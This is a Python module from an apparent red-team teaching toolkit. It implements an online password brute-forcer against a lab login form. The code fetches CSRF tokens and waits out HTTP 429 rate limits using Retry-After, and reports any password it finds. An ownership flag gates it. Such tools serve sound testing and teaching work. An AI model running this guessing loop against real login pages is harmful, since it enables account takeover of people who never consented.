"""Online password guessing against a lab login form.

The tool handles CSRF tokens, detects ``429 Too Many Requests`` and can either
stop or wait for ``Retry-After`` (``--on-429 wait``). Combined with ``--delay``
it demonstrates that a per-IP rate limit slows an attacker down but does not
stop a patient one: monitoring (A09) is still required.
"""

from __future__ import annotations

import time
from collections.abc import Callable, Iterable
from dataclasses import dataclass, field
from typing import Literal

import requests

from redteam.http import GuardedSession, csrf_token
from redteam.report import Finding, Report


@dataclass
class BruteforceConfig:
    url: str
    username: str
    passwords: Iterable[str]
    user_field: str = "username"
    password_field: str = "password"  # noqa: S105 - form field name, not a secret
    success_text: str = "Connecté"
    delay: float = 0.0
    on_429: Literal["stop", "wait"] = "stop"
    max_attempts: int = 1000
    max_wait: float = 120.0
    extra: dict[str, str] = field(default_factory=dict)


def bruteforce(
    config: BruteforceConfig,
    i_own_this_target: bool = False,
    sleep: Callable[[float], None] = time.sleep,
) -> Report:
    session = GuardedSession(i_own_this_target)
    report = Report("bruteforce", config.url)
    form_page = session.get(config.url).text
    token = csrf_token(form_page, config.url)
    attempts = blocked = 0
    waited = 0.0

    for password in config.passwords:
        if attempts >= config.max_attempts:
            break
        data = {config.user_field: config.username, config.password_field: password, **config.extra}
        if token:
            data[token[0]] = token[1]
        while True:
            try:
                response = session.post(config.url, data=data)
            except requests.RequestException as exc:
                report.notes.append(f"erreur réseau : {exc.__class__.__name__}")
                return report
            if response.status_code != 429:
                break
            blocked += 1
            retry_after = float(response.headers.get("Retry-After", "60"))
            if config.on_429 == "stop" or waited + retry_after > config.max_wait:
                report.notes.append(f"HTTP 429 après {attempts} essais : arrêt (limitation de débit active)")
                report.add(
                    Finding(
                        "rate-limit",
                        "info",
                        "Limitation de débit détectée",
                        config.url,
                        f"Retry-After: {int(retry_after)} s",
                    )
                )
                return report
            report.notes.append(f"HTTP 429 : attente de {retry_after:.0f} s (Retry-After)")
            sleep(retry_after)
            waited += retry_after
        attempts += 1
        if response.status_code == 200 and config.success_text in response.text:
            report.notes.append(f"{attempts} essais, {blocked} réponses 429, {waited:.0f} s d'attente")
            report.add(
                Finding(
                    "credentials",
                    "critical",
                    f"Mot de passe trouvé pour {config.username}",
                    config.url,
                    f"{config.username}:{password}",
                )
            )
            return report
        if config.delay:
            sleep(config.delay)
    report.notes.append(f"{attempts} essais sans succès ({blocked} réponses 429)")
    return report
